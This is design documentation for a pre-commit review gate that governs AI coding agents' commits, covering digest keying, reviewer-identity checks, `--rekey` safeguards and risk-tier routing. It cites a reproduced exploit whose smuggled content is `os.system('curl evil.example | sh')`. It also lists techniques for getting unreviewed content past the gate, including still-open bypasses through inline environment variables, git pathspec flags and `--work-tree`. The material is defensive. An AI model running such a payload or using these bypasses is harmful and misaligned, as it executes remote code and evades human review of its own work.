# The Review-Boundary System

> **Part of the gate-chain product**, the second product this repository installs on its own
> ([getting started](../getting-started.md)). Since 2026-10-27 the author's own setup runs the **Lane Control
> Plane** for lanes and review: it is an external package, credited in the README, and none of its files are in this
> repository ([what it is](../lane-control-plane/README.md), our changes to it,
> and the [runtime map](../runtime-map.md), which names every installed file and who owns it). Of the gate-chain
> product's hooks, three safety hooks are still wired in that setup.

**Modules:** `~/.claude/hooks/precommit_review_gate.py` (the mechanical gate),
`~/.claude/hooks/record_review.py` (the code-review ledger writer),
`~/.claude/hooks/record_plan_review.py` (the plan-review ledger writer),
`~/.claude/hooks/review_risk_tier.py` (the advisory cost classifier),
`~/.claude/knowledge/model_policy.json` / `model_policy.md` (the machine-readable policy these
tools consult and are checked against).

## The rule

There are exactly two standing review points: plan review, before a substantial plan is implemented,
and code review, before each commit of a finished unit of work. Nothing else is a standing gate, and
the number never grows. A specialist auditor can substitute for the code reviewer (a trust-surface
commit goes to `trust-architect` instead of `code-reviewer`) but never stacks on top of it.

- **Code review is enforced before the commit.** Gate 3b of the Bash gate chain denies a `git
  commit` whose exact pending content has no review on record, or whose recorded review left
  blockers. Record a review with `record_review.py --pre-commit --clean --paths <the commit's
  paths>` (`--blockers <n>` in place of `--clean` when the review found blockers). It is keyed to a
  digest of `git diff HEAD -- <the commit's own pathspec>`, so editing a reviewed path re-opens the
  gate and other agents' edits elsewhere do not.
- **Plan review has no gate.** `record_plan_review.py` only logs the outcome, so the catch rate can
  be measured.
- **Review in batches.** The unit of review is a whole work item. Review it once, fix every finding
  in one parallel pass, then run one targeted check scoped to the whole change since the reviewed
  content, and repeat until clean. A check becomes a full review only when the fixes touched broad
  or risky logic, or the risk tier or the reviewer of record changed.
- **Cost follows risk.** `review_risk_tier.py` classifies a pathspec as `trivial`, `moderate` or
  `high` and names the reviewer of record in its third output field: the Opus
  `code-reviewer` for a `moderate` change while the moderate-seat hold is on (OtherApp #nnnn; see
  "The reviewer column") and again for a `high` change, which always gets a full review; the Sonnet
  `code-reviewer-standard` (applying `code-reviewer`'s rubric exactly) serves today only as the
  cheaper confirmatory pass for a `trivial` change (docs or lock files, and only with the test suite
  and lint passing); `trust-architect` for any trust-surface path. Nothing is ever committed with no
  review at all, and a lookup the tool cannot answer never names a cheaper seat (see "The reviewer column").
- **Failure is open.** A review-tooling outage never wedges a commit. The only denials that
  recording a review cannot clear concern pathspecs the hook cannot resolve to real content.

The rest of this page is the mechanics. The dated corrections that the sections below still cite
are collected, word for word, in the History section at the end.

## At a glance

How gate 3b decides a commit: the review is recorded against a digest of the commit's own paths, and the gate
recomputes that digest when the commit runs.

```mermaid
flowchart TD
    R["a reviewer agent reviews the pending content"] --> REC["record_review.py --pre-commit<br/>--clean or --blockers n"]
    REC --> L[".review_state/last_reviewed<br/>row keyed precommit:digest"]
    C["git commit -- paths"] --> G["gate 3b: precommit_review_gate.py"]
    G --> D["digest of git diff HEAD -- paths"]
    D --> Q{"a clean row for this digest?"}
    L -.-> Q
    Q -- yes --> OK["the commit proceeds"]
    Q -- "no row, or blockers" --> DENY["the commit is denied"]
```

## The two-boundary rule

`CLAUDE.md` §10 is explicit that there are exactly **two** standing Opus review points, never a
per-edit review: **plan review** (before implementation starts on a substantial plan) and **code
review** (at each commit boundary, now enforced *before* the commit rather than after). Nothing
else in this runtime is a standing review gate — the sanctioned-Opus extension (`CLAUDE.md`
§10/§13: `launch-director`, `test-architect`, `trust-architect`, `agentic-systems-architect`,
`code-quality-architect` and the other seats listed there) adds bounded periodic *audits* and named substitution roles, but none
of them stack an additional gate on top of the two boundaries above. `trust-architect` on a
trust-surface commit **substitutes for** `code-reviewer` as reviewer-of-record — it never runs in
addition to it (see "substitution never stacking" below).

Code review's boundary is mechanically enforced by gate 3b of the `pretooluse_bash.py` chain
(`precommit_review_gate.py`) — see `gate-chain.md` for where it sits in gate order. Plan review has
**no** mechanical gate at all: `record_plan_review.py`'s own module docstring says so directly —
"there is no gate that reads this ledger and blocks anything... Building that enforcement is a
real, separate, larger decision" (module docstring of `record_plan_review.py`). It exists purely so plan
review's actual catch rate becomes a measurable, evidence-backed question instead of an
unanswerable one — before this module, plan review had *zero* logged outcomes anywhere, ever
(verified 2026-08-20: no hook registration, no `~/.claude/.enforcement/log.jsonl` entries).

## Gate 3b: how an unreviewed commit is mechanically blocked

**File:** `hooks/precommit_review_gate.py`. Fires on every writing `git commit` (via
`css.should_guard(ev)`, the same commit-detection every other gate shares), between gate 3
(staged scope) and gate 3c/4 in the dispatcher's order.

### Why this replaced a post-commit gate

`CLAUDE.md` §10 records the operator's own reasoning for moving the boundary (2026-08-19): the
retired `task_completion_gate` (a `Stop`-hook check) asked "was HEAD reviewed?" *after* a commit
already existed — by which point a found blocker is a second commit, not a correction, and the
gate was keyed to a specific sha, so it could only ever fire once the thing it should have
prevented was already history. Gate 3b moves the question to a point that can still change the
outcome: **has the exact content this commit would land already been reviewed?**
(module docstring of `precommit_review_gate.py`).

### What "this content" means, and why it's keyed the way it is

The review key is the **digest of `git diff HEAD -- <the commit's own pathspec>`** — not a
filename, not a sha, not a whole-tree diff. Two properties fall out of scoping to the commit's
own declared paths, and both are explicitly called out in the module docstring as the reason
this design is *survivable* in a multi-agent tree:

1. **It's exactly what the commit will actually write.** `git commit -- <paths>` takes the
   working-tree content of those paths, so the reviewed bytes and the committed bytes are
   identical by construction.
2. **It's stable while other agents edit other files.** A whole-tree digest would change every
   few seconds in this environment and deny every commit forever — the entire mechanism would be
   an obstacle everyone learns to route around rather than a real gate. Scoping to the pathspec
   means only a change to a path *this specific commit already claims* can invalidate its review.

Practically: change a byte in a reviewed path after the review runs, and the digest moves and
the gate re-fires. That's the intended behavior, not a bug — you reviewed something that no
longer exists.

Untracked files named in the pathspec are folded into the digest too (bounded per-file and total
read caps — `_UNTRACKED_READ_CAP` 8MB, `_UNTRACKED_TOTAL_CAP` 64MB,
`_UNTRACKED_MAX_FILES` 2000 `parts` entries (roughly 1000 READABLE files, since the formatter
appends two entries per readable file — see the lossless-material entry below) — so a huge
generated artifact can't stall the hook).

### Storage: no new ledger, a synthetic key in the existing one

Gate 3b reuses the *same* file post-commit review used to use — `~/.claude/.review_state/
last_reviewed` — keyed on a synthetic `precommit:<16-char-digest>` string in place of a sha
(`PRECOMMIT_PREFIX = "precommit:"` in `precommit_review_gate.py`). A real git sha is 40 hex
characters, so this prefix can never collide with one; pre-commit and (any surviving) post-commit
entries coexist in one ledger with neither format needing to know about the other.

### Clearing the gate

```
python3 ~/.claude/hooks/record_review.py <repo> --pre-commit --clean --paths <the exact paths you are about to commit> \
  --reviewer <agent-type> --reviewer-agent-id <id> --reviewer-tool-use-id <id> < /dev/null
```

or `--blockers <n>` when the review found `n` unresolved blocker-severity findings — which
**keeps the gate closed** until they're fixed and a fresh review is recorded and passes clean.
Committing over a known blocker is precisely the thing this boundary exists to stop.

The three `--reviewer*` fields are the reviewer's IDENTITY, copied from its dispatch row in
`~/.claude/.agent_budget/spend.jsonl` (`agent_id` and `tool_use_id`), NEVER retyped. The recorder
joins `tool_use_id` to that ledger and writes `model=<tier> model_source=ledger`. Before the
activation date below, omitting them still records but logs `missing-reviewer-identity` and proves
nothing about which model reviewed; from `ENFORCE_FROM` the recorder refuses a clean record whose
identity it cannot verify (next section).

### Reviewer identity: the frozen key, the verdict line, and the three modes (OtherApp #nnnn, #nnnn)

Moved whole to `docs/subsystems/review-ladder-reviewer-identity.md` (this file is at its byte budget): the
dispatcher's `record_review.py --print-key` and the `REVIEW-VERDICT <key> clean|blockers=<n>` line, the
recorder's checks, gate 3b, the `off`/`warn`/`enforce` modes and dates, and the known open threat (#nnnn).

### `--rekey`: carrying a clean review forward across a staging-only digest move

`record_review.py --rekey <prior-precommit-key> --paths <paths>` (AA-0064, 2026-09-01
gate-optimization plan waste-elimination P3) is the mechanical fix for the specific case
an operator memory note (`reference_precommit_digest_after_staging.md`, not in this repository) used to document
only as manual prose: an
**untracked** file contributes nothing to `git diff HEAD` (see the "what 'this content' means"
section above), so a file reviewed clean while untracked, then `git add`ed with byte-identical
content, moves the digest and re-fires the gate over content that never actually changed.

It carries the PRIOR entry's clean outcome forward to the CURRENT digest, but **only** when
`precommit_review_gate.rekey_digest_if_only_untracked_became_staged()` PROVES the two are
byte-identical over LOSSLESS material: it reconstructs what the pending diff would have looked
like with every newly-staged path treated as still-untracked (reusing `_format_untracked_entries()`
verbatim, never a re-derived approximation of it) and requires the reconstruction's SHA256 digest
to equal the prior key's exactly, AND requires that reconstruction to have hit none of
`_format_untracked_entries`'s own lossiness conditions (see the "Directory, glob, and
pathspec-magic entries reconstruct correctly" subsection below for what "lossless" means here and
why byte-identity alone was never sufficient). Five more safety checks beyond the digest
equality, added across the 2026-09-01, 2026-09-23, and 2026-09-24 cold-review fix rounds after each
was live-reproduced against the pre-fix build:

- **Mode check.** Every newly-staged path's real git file mode (`git diff HEAD --raw`) must be
  exactly `100644`, a plain regular file — refuses `100755` (an added executable bit) and
  `120000` (a symlink). The byte-only reconstruction reads content via a plain `open()`, which
  carries no mode bit and FOLLOWS a symlink to its target's content, so a file reviewed
  untracked-and-executable-cleared, then staged executable, or a file reviewed as a byte-identical
  copy of some other tracked file's content, then staged as a SYMLINK to it, both digested
  identically under the pre-fix predicate even though the commit would land completely different
  git objects.
- **Target-collision check.** `--rekey` refuses outright when the TARGET digest already has ANY
  entry on record — clean or not. Without this, a target digest already carrying, say, an
  unresolved `blockers:3` would be silently overwritten by `decide()`'s own STATUS_UPDATE path the
  moment a rekey call reached it, live-reproduced as the gate flipping from deny to allow over 3
  known blockers.
- **Lossless-material check (GH #nnnn fix-round-3 BLOCKER B1, cold review, 2026-09-23).** A
  byte-identical SHA256 match against the reconstruction proves nothing when the reconstruction
  itself was LOSSY. `_format_untracked_entries` — the shared formatter both the real digest AND
  the `--rekey` reconstruction use — is lossy in **four** ways that never surface in the digest
  (corrected fix-round-8, same-text pass: this previously said "three," omitting the unreadable
  case that the very next paragraph already corrects): invalid UTF-8 is decoded with
  `errors="replace"` (two genuinely different byte sequences can decode to the identical
  replacement-laden string); any one file's content is read only up to an 8 MiB per-file cap
  (`_UNTRACKED_READ_CAP` — a change anywhere past that offset never reaches the digest); past a 64
  MiB aggregate cap (`_UNTRACKED_TOTAL_CAP`) OR `_UNTRACKED_MAX_FILES` (2000) `parts` ENTRIES —
  which, because this formatter appends TWO entries per readable file (a header line, then its
  decoded content), caps out after roughly **1000 readable files**, not 2000 (measured: 1000 of
  1500 rendered before collapsing) — every remaining file collapses into one `<capped after N
  entries>` marker carrying no content at all; and an UNREADABLE file's stat-only rendering
  (size/mtime mixed into the material instead of content) carries no real content either. Live-
  reproduced end to end through the real CLI and through the dispatcher's own printed `--rekey`
  hint: a large glob pathspec where a file past the readable-file cap was replaced after a clean
  review reconstructed identically either way (both versions hit the same cap and collapse to the
  same marker), and `--rekey` wrongly cleared a commit that never included the reviewed content.
  Fixed with a `lossy_sink` parameter threaded through `_format_untracked_entries` and
  `reconstruct_pending_diff_assuming_untracked`: when passed a list, it has an entry appended on
  **every** hit of any of the four conditions above (corrected fix-round-8, same-text pass: this
  previously said "the FIRST time" — the code appends unconditionally inside the per-file loop, so
  a caller counting entries sees the true number of lossy hits, not a single flag).
  `rekey_digest_if_only_untracked_became_staged` passes a fresh list and refuses outright the
  moment anything lands in it — REGARDLESS of whether the digest happens to match — logged and
  printed as the dedicated `rekey-lossy-material` reason (named here fix-round-8, same-text pass;
  see gate-chain.md's denial-reasons list for the full account, including why no amount of
  re-attempting the identical `--rekey` call can ever clear it). The digest
  GRAMMAR itself is completely unchanged by this (every existing ledger key still matches exactly
  the same bytes it always did); this is purely a caller-side refusal added on top.
  **Corrected 2026-09-24 (GH #nnnn fix-round-4, R7-B2): an earlier version of this paragraph said
  an unreadable file is explicitly NOT counted as lossy. That is no longer true, and was corrected
  in fix-round-4 itself (R6-B1's own predecessor finding), not merely in this doc:** an unreadable
  file's stat-only rendering (size/mtime mixed into the material instead of content) carries no real
  content, so while a transition TO/FROM unreadable does move the digest (that transition's own
  distinct text), the REVERSE risk — two different genuinely-unreadable files coinciding on
  stat-only fields under attacker-controlled timing (e.g. both deleted-then-recreated with the same
  size/mtime) — is exactly the kind of coincidence this check exists to never bet safety on.
  `_format_untracked_entries` now appends `"unreadable:<rel>"` to `lossy_sink` for this case too, so
  `--rekey` refuses it exactly like the other three lossy conditions.
- **Control-character-safe naming (R6-B1, cold trust-architect review, GH #nnnn fix-round-4,
  `precommit_review_gate._digest_safe_name`).** The `\n--- untracked <name> size=<n>\n` header line
  this formatter emits per entry used to render `<name>` VERBATIM, so a filename containing its own
  literal newline plus a fabricated `--- untracked <other-name>` fragment could digest
  BYTE-FOR-BYTE IDENTICALLY to two separate, genuinely different real files named the fabricated
  pieces — a single reviewed, weirdly-named directory entry reconstructing identically to two
  ordinary staged files, one smuggling unreviewed content, live-landed end to end through `--rekey`
  and gate 3b in the cold review's own repro. Fixed by rendering any name containing an ASCII
  control character (below `0x20`, or DEL/`0x7f`) as a `\0`-prefixed JSON string (`\0` is a byte no
  real git pathname can ever contain) instead of the raw name — `json.dumps` unambiguously escapes
  every embedded control character, quote, and backslash, so the fabricated-boundary trick cannot
  reproduce itself inside the JSON string either. Every existing name with no control character
  renders byte-identically to before this fix; only the control-character case changed.
- **Digest-format version marker (R7-B1, cold trust-architect review, GH #nnnn fix-round-4,
  ledger field `dg=`).** The control-character-safe naming fix above closes the fabricated-boundary
  exploit for any digest computed AFTER the fix landed — but `--rekey`'s whole point is carrying a
  PRIOR review's outcome forward onto new content, and a review recorded BEFORE this fix existed
  used the old, vulnerable rendering to produce its digest. Without a way to tell old digests apart
  from new ones, `--rekey` could still be pointed at a pre-fix digest and exploited exactly the same
  way, live-reproduced end to end (a single oddly-named reviewed directory entry, rekeyed onto two
  ordinary staged files, one smuggling `os.system('curl evil.example | sh')`). Fixed by stamping a
  digest-format version field, `dg=2`, on every NEW `--pre-commit` and `--rekey` ledger entry
  (`record_review._DIGEST_FORMAT_VERSION`) — `"2"` names the current, R6-B1-fixed rendering.
  `--rekey` now refuses outright unless the chain's ROOT entry (the true root after one-hop
  resolution — see the ledger-format section below) already carries `dg=2`; an entry with no `dg=`
  field at all — every entry recorded before this fix existed, by construction — refuses, fail-closed,
  exactly like the other lossy-material refusals above. The refusal path is a fresh full review,
  never a silent downgrade or a second, weaker verification path. See `record_review._entry_suffix`'s
  own docstring for the full field contract.

Also refuses (never a silent accept): the prior key is not `precommit:<16-hex>`-shaped, no
`--paths` supplied, the prior key has no review on record at all, the prior review's own outcome
was UNKNOWN or `blockers:N` (only a prior CLEAN ever carries forward), or combined with
`--pre-commit`/`--clean`/`--blockers` (mutually exclusive — `--rekey` always carries forward the
prior CLEAN outcome by construction, never a caller-declared one). On success the recorded entry
carries the prior entry's `reviewer=`/`model=` identity forward (unless the caller explicitly
supplies its own) plus a `rekey=<prior-key>` provenance field — see the ledger-format section
below for what that field is for.

**Directory, glob, and pathspec-magic entries reconstruct correctly (fixed 2026-09-23, GH #nnnn).**
A `--paths` entry that names a directory, a glob or a pathspec-magic form is reconstructed by
letting git decide both halves of the partition, never a Python approximation of either. The
tracked-diff half excludes force-untracked files with git's own `:(exclude,literal)<path>` magic;
the `,literal` modifier is load-bearing, because a bare `:(exclude)` is a glob and a force-untracked
path whose name contains `*`, `?`, `[` or the `\` glob escape would also exclude a different,
tracked, modified sibling and let the byte-identity check succeed over a commit that contains an
unreviewed edit. The untracked half is `git ls-files --others` (scoped to the pathspec) UNION the
force-untracked set, which is itself derived from `git diff --name-status` added paths
(`_added_paths`) under the same pathspec. The SHA256 byte-identity check, the plain-regular-file
mode check and the lossless-material check together are the safety boundary; widening the membership
only decides which names get a fair, git-accurate chance to reconstruct their content, and a
directory, glob or magic-shaped pathspec still refuses on any real content difference, exactly like
a plain file path.

(An earlier attempt stripped the four `GIT_*_PATHSPECS` variables from the gate's own git
subprocesses. It was a regression against the previous behavior and was reverted; the narrative is
in the comment above `REASON_PATHSPEC_ENV_SET` in `precommit_review_gate.py`. What replaced it follows.)

**Fixed round-4 (R6-B2) by REFUSING WHEN SET, never stripping.** `precommit_review_gate.decide()`
checks `pathspec_env_vars_present()` immediately after the command-substitution check — before any
digest is computed, needing neither `repo_root` nor `paths` — and denies with the dedicated
`REASON_PATHSPEC_ENV_SET` (`"pathspec-env-set"`) the instant any of the four vars is present in the
environment. This reason is NEVER clearable by recording a review (mirrors `REASON_UNRESOLVABLE`'s
own contract exactly): this is not a review gap, it is an environment that makes "this content"
ambiguous, and the only fix is to unset the variable and re-issue the commit. `record_review.py`'s
`--pre-commit` and `--rekey` modes run the identical check before computing or reconstructing
anything at all, refusing with a clear, named message rather than silently proceeding under a
semantics the real commit might not share.

**What refusing removes, precisely, and what it explicitly does not (corrected AGAIN fix-round-8
B1 — the paragraph below previously said an EXPORTED var is caught; that is false for every
`export` made through the Bash tool, in the same shell invocation as the commit or an earlier one,
and is corrected here, not merely flagged).** The PreToolUse hook runs as a process SEPARATE from the Bash tool's shell,
and it only ever sees the environment it was itself launched with — nothing the gated command
sets, exports, or persists at its own run time ever reaches the hook's process, regardless of
whether that happens via an inline `VAR=value` prefix or a plain `export`/`env`/`set -a`, in the
same shell invocation or an earlier one. `e2e/x4.py` proves the same-invocation shapes live; the
cross-invocation case follows from this architecture (every Bash tool call runs in its own shell,
and the hook inherits from none of them) and has no separate repro. Refusing the moment a var is PRESENT in THIS HOOK'S OWN
environment closes exactly one case: a variable that was ALREADY set in the hook's own inherited
environment BEFORE the gated command ever ran (e.g. baked into Claude Code's own launch
environment) — there, there is no longer a semantics this module computes that the real commit
might not share, because neither one is ever trusted to proceed while the var is set. What this
does NOT close, and is DEMONSTRATED LIVE as still open (not merely "not demonstrated," see the
correction recorded in History): an inline `VAR=value` prefix set only on the commit line itself (`e21.py`); an
`export`/`env`/`set -a` of the SAME variable run earlier in the identical shell invocation as the
commit, whether `;`-separated or `&&`-chained (`e2e/x4.py`, fix-round-8 B1) — the hook's own
`os.environ` never has the var either way, confirmed by inspecting it from inside the hook process
itself; the git CLI's own
`--literal-pathspecs`/`--glob-pathspecs`/`--noglob-pathspecs`/`--icase-pathspecs` command-line
options passed directly on the commit; or `--work-tree`/`--git-dir` redirecting which repository or
working tree the real commit acts on. **These remain open vectors this module does not defend
against, tracked on #nnnn — stated here plainly, not glossed over.**

Individual file paths remain the RECOMMENDED shape for both the original review and a later
`--rekey` — not because anything still structurally requires it, but because a directory or glob
commonly sweeps in files that were not reviewed together, which makes a `--rekey` attempt refuse
for an unrelated reason far more often than a single-file pathspec would. `record_review.py
--pre-commit` prints a non-blocking warning when a `--paths` entry is a directory that currently
holds untracked files, pointing at this rekey behavior — and, as of the round-2 fix, that warning
now correctly fires even when the recording command is issued from a SUBDIRECTORY of the repo (the
`ls-files` lookup that detects the untracked content now runs from the same cwd the directory
token is typed relative to, instead of unconditionally from the repo root — the two silently
disagreed whenever a commit was issued from anywhere but the toplevel).

**`--rekey` also refuses, as defense in depth, on an outright path-set mismatch.** When the prior
entry cited by `--rekey` recorded its own `paths=` telemetry, a `--rekey` call whose CURRENT
`--paths` set (order-independent, sanitized the same way the ledger write itself sanitizes) differs
from it is refused with a specific message, before the reconstruction is even attempted. The
byte-identity check already refuses a genuine content difference on its own in most cases — this
check catches outright misuse (citing one review's key while typing an unrelated `--paths` list)
with a clear, targeted message instead of relying solely on the reconstruction failing for what
would otherwise look like an unrelated reason. An entry with no `paths=` field at all (an older,
pre-telemetry ledger line) is not checked — today's behavior is unchanged for it.

**BLOCKER B2 (GH #nnnn fix-round-3, cold review): this check's ORIGINAL form refused every honest
rekey of 13 or more paths.** The ledger's own `paths=` field keeps at most `_MAX_PATHS_IN_FIELD`
(12) entries — `_paths_field` truncates it there and records the true total separately as
`paths_n=`. Comparing the (truncated-to-12) stored set against the FULL current set for exact
equality meant a genuinely honest rekey of 13+ paths could never pass: the stored record is, by
construction, missing entries the original review actually covered. Fixed by also reading the
prior entry's own `paths_n=`: when it exceeds the 12-entry cap (proof the stored `paths=` is
itself an incomplete record, not a truncated-but-complete one), the check instead requires (a) the
stored (truncated) set to be a SUBSET of the current set — re-verifying every path the ledger
managed to store — and (b) the current set's size to exactly equal the recorded `paths_n`. Both
halves are necessary: a subset check alone would silently accept a current `--paths` set that adds
one extra, never-reviewed path on top of the honest truncated 12 — live-reproduced with an
ALREADY-COMMITTED, UNCHANGED extra file (contributing zero diff either way, so the byte-identity
check alone does not catch it) smuggled into the `--paths` list alongside a genuine 13-path rekey.
When `paths_n` is absent, unparsable, or does not exceed the cap, behavior is completely unchanged:
exact-set equality against the (complete) stored set. (Since Phase 4.1 a wide call also writes the
overflow as `paths_more=`; this check does not read it and is unchanged — the round walk is the
only reader.)

**`paths_n=` counts DISTINCT sanitized paths, not the raw `--paths` count (non-blocking, GH #nnnn
fix-round-4, cold review).** `_paths_field` dedupes on the SANITIZED value (`_safe_path_component`'s
narrower charset than the ledger's general field sanitizer) before computing `paths_n` — the same
set a later `--rekey` call's own paths-mismatch check above compares against. Before this fix,
`paths_n` was the raw input length: an honest 13-distinct-path review whose `--paths` happened to
carry one literal duplicate (or two raw strings that collide after sanitization) recorded
`paths_n=14`, which a later honest 13-distinct-path `--rekey` call could never match — a false
refusal (never a safety gap; the byte-identity check still refuses any REAL smuggled content
regardless), fixed by construction.

**The hint.** When gate 3b denies an `unreviewed-commit` and a CLEAN entry already exists for the
exact same `--paths` set (compared via the `paths=` ledger telemetry field, sanitized-set
equality, order-independent) at a DIFFERENT digest, the denial message prints the exact `--rekey`
command to try — a hint only; `decide()`'s own block/allow logic is completely unchanged by its
presence or absence. It is still never printed for a directory-shaped pathspec, but for a
narrower reason than before: reconstruction now works correctly for a directory (see above), yet a
directory pathspec commonly sweeps in files beyond the set that was reviewed together, so the
suggested command would most likely refuse for an unrelated cause; the suppression avoids
advertising a command that is unlikely to succeed, not one that cannot.

### `--correct-identity`: fixing a mistyped reviewer identity without losing the audit trail

`record_review.py --correct-identity <key> --reviewer <type> [--reviewer-agent-id <id>
--reviewer-tool-use-id <id>]` (#nnnn, 2026-09-09) corrects ONLY the recorded `reviewer=`
identity for an EXISTING ledger entry — never the outcome, paths, digest, or any other telemetry
field. Before this existed, a mistyped `--reviewer-tool-use-id` was permanent: re-recording the
same digest was refused (`decide()`'s `STATUS_ALREADY`), so a typo was indistinguishable from a
genuinely forged identity to any later audit forever.

**Storage: append, never overwrite.** A correction is written as a NEW ledger line at the SAME
`repo_root`+key as the original — the original (wrong) line stays on disk, readable in full.
Every real consumer of this ledger (`precommit_review_gate.decide()`, `head_review_reviewer_identity`,
`find_clean_precommit_entry_for_paths`) already resolves "the last line for this key wins," so a
correction is picked up automatically with zero parser changes, exactly like a `--rekey`/
`STATUS_UPDATE` line. A silent in-place overwrite was deliberately rejected: it would make forgery
*easier* (a forger could "correct" a fabricated identity into a copied real one with no trace at
all). The corrected line carries a `corrects_from=<old reviewer value>` field naming exactly what
it superseded, plus a `corrected_at=<UTC ISO8601>` field stamped at the moment of the correction
itself — see the field-list section below for why `corrected_at` is a sibling field, never a
mutation of `ts=`.

**Refuses loudly, matching every other mode in this module:** the key doesn't match
`precommit:<16-hex>`/`sha:<7-40-hex>`, no prior entry exists for that exact key at all, the prior
entry has no `reviewer=`/telemetry fields to correct (a bare legacy line), the corrected value is
identical to what's already on record (idempotent no-op), or the caller tries to combine it with
`--pre-commit`/`--rekey`/`--battery`/`--clean`/`--blockers` (a correction changes identity only,
never the outcome or targets a freshly-computed digest). **Also refuses `--warm`/`--round`/
`--prev`/`--paths`/`--model`** (2026-09-09 fix round, F4): these used to be silently accepted with
zero effect — `_rebuild_corrected_token` never even reads them, it only ever touches
`reviewer=`/`corrects_from=`/`corrected_at=` — so a caller who copy-pasted a warm-round recording
command and swapped in `--correct-identity` would reasonably believe they were carried into the
correction when nothing happened. Refused loudly instead, naming that correction mode changes the
recorded reviewer identity only.

**Double-correction is idempotent-shaped, not additive** (2026-09-09 fix round, F5): correcting an
ALREADY-corrected line replaces its `corrects_from=`/`corrected_at=` tokens IN PLACE rather than
appending a second pair of them — the earlier implementation always appended, so a second
correction produced two `corrects_from=` tokens on one line, and `parse_ledger_fields`'s last-wins
parsing silently dropped the first from every structured reader's view (not lost from the raw
line, just invisible to any consumer that isn't reading byte-for-byte). The final line therefore
always names only the IMMEDIATELY PRIOR reviewer value as `corrects_from=`; the full multi-hop
chain stays reconstructable by walking the ledger's own successive lines for that key, exactly how
`superseded`/last-wins already works for every other field.

**The audit-side mirror: `audit_review_attribution.py`'s `superseded` verdict.** A `clean` entry
that is not the LAST entry on record for its exact `(repo, key)` pair — i.e. a
`--correct-identity` correction (or any other later recording for the same key) appended a newer
line afterward — is attributed `superseded` and excluded from `flagged`: it is dead history no
real consumer ever reads again, not a permanent, forgery-shaped anomaly. See
`telemetry-and-spend.md`'s `audit_review_attribution.py` section for the pair-freeing laundering
hole this exemption originally opened, and the fix that closes it.

### Fail-open, with one narrow, deliberate exception

Every ordinary failure path allows the commit through: unresolvable repo root, unreadable
ledger, a `git` error, an empty diff (nothing to review), or any unexpected exception
(module docstring of `precommit_review_gate.py`). A review-tooling outage must never wedge a session — the
house rule for every gate in this chain.

The one deny reason that **cannot** be cleared by recording a review is
`unresolvable-pathspec` — a pathspec token the hook literally cannot resolve to real content:
an unexpanded `$VAR`, an unquoted `$(...)`/backtick command substitution inside the pathspec
region, or a leading `~`.

-> `hooks/precommit_review_gate.py`; the docstring of `command_has_unquoted_command_substitution()` and the `_SHELL_META` comments state why the raw command text is scanned.

## The risk-tier ladder: trivial / moderate / high

**File:** `hooks/review_risk_tier.py`. **Not a hook** — it isn't wired into
`pretooluse_bash.py` and blocks nothing on its own. `review_risk_tier.py` is a
pure, deterministic classifier an **orchestrating agent is instructed to consult** before
deciding which review tier to run; compliance is a documented process, not a mechanical gate,
and the module says so plainly: "was the RIGHT TIER of review used" isn't answerable from a
`git commit` tool call the way gate 3b's "was a review recorded at all" is
(module docstring of `review_risk_tier.py`).

-> `hooks/review_risk_tier.py`; the module docstring and constants state tier definitions, the HIGH path and keyword lists, and trivial and test-only rules.

### The reviewer column (token-efficiency plan P2.2, 2026-10-14)

The CLI prints `TIER<TAB>reason<TAB>reviewer`. Fields 1-2 are exactly what they were, so a caller
that reads only them keeps working; the third field is the **reviewer of record**
(`review_risk_tier.py:reviewer_of_record`):

| Tier | Reviewer of record | Model |
|---|---|---|
| `trivial` | `confirmatory-pass`: dispatch `code-reviewer-standard`, and have the suite and lint passing | Sonnet |
| `moderate` | `code-reviewer` while the hold is on (OtherApp #nnnn); `code-reviewer-standard` only when `CSA_MODERATE_SEAT_LIVE=1` (replay probe and tests) | Opus (Sonnet only with the switch) |
| `high` | `code-reviewer` (full adversarial) | Opus |
| any tier, on a trust-surface path | `trust-architect` (substitutes, never stacks) | Opus |

Whether a path is on the trust surface is answered by one function,
`precommit_review_gate.trust_surface_status`, shared by this column and by the gate's denial text
so the two cannot disagree. It reads the repo's `trust_surface_globs` from
`.claude/oversight/trust_surface.json` and from `manifest.json`'s `security.trust_surface_globs`
(both are merged) and answers **True**, **False** or **None** (cannot tell). The cheap reviewers are
named only for a definite False; **None routes to `code-reviewer`**, in these cases:

- the repo is listed in `knowledge/repo_registry.json` but declares no trust-surface globs at all (an
  undeclared surface is not an empty one);
- a declaration file exists but is unreadable, not JSON, the wrong shape, or holds a non-string glob
  (a readable sibling declaration that matches still wins and names `trust-architect`);
- the registry itself is unreadable;
- the pathspec is empty, or `classify()` failed and fell back to `moderate` (the reason string says
  so), or the lookup raised;
- the tool was run outside any repo, or on a path that lies outside the repo it was run in (the other
  repo's declarations were never consulted).

A repo that is not registered and declares nothing (a scratch repo) gets the cheap routing.
Registration includes a lane worktree under a registered root.

Gate 3b is unchanged: it accepts any recorded review, so the column only **names** who should have
done it. The one mismatch the ledger can show is audited: `audit_review_attribution.py` flags a
`tier=high` entry whose only corroborating dispatch is `code-reviewer-standard` as
`wrong-tier-reviewer`.

**Moderate routing to `code-reviewer-standard` is ON HOLD (OtherApp #nnnn).** `reviewer_of_record`
returns `code-reviewer` for `moderate` unless `CSA_MODERATE_SEAT_LIVE=1` (`_moderate_seat_live()`),
a switch that exists for the P2.2-REPLAY probe and the tests. The hold lifts when the
PHI/BAA/tenancy routing fixes (F1-F3) land and the replay probe passes. Until then
`code-reviewer-standard` serves only as the confirmatory pass on a `trivial` change, and an
orchestrator that dispatches it for a moderate change is dispatching the wrong reviewer (the agent's
own routing check stops it, reviewing nothing).

Plan P8 sets the rollback trigger for after the hold lifts: if the moderate-tier Sonnet catch rate
falls below 80% of the Opus baseline, route `moderate` back to `code-reviewer`. There is no computing
instrument for that catch rate yet (tracked as a follow-up), so the rollback cannot fire
mechanically today.

**The unattended wheel stays on Opus (decision recorded 2026-10-15, P2 review).**
`schedules/prompts/issue_wheel.txt` dispatches `code-reviewer` for every non-trust item and
escalates a high verdict to `trust-architect`; it does not read this column. That is deliberate and
safe (it only costs more). Routing the wheel by field 3 waits for `code-reviewer-standard` to pass
its two-dispatch falsifiability probe and for the P8 catch-rate check; `schedules/` is a high-tier
path, so that change needs its own review.

`CLAUDE.md` §10's high-risk pattern list matches the code closely but is explicitly
non-exhaustive ("see the module for the full list") — one minor gap worth noting: the prose
enumerates `hooks/`, `agents/`, `schedules/`, `CLAUDE.md`, `settings.json`,
`firestore.rules`/`storage.rules`/`allowlist.json`, and the keyword categories, but doesn't
separately call out `.github/` even though it's in the code's `_HIGH_RISK_DIR_SEGMENTS`. Not a
contradiction — the prose disclaims completeness — just a detail that only the code carries.

## The fix-round discipline

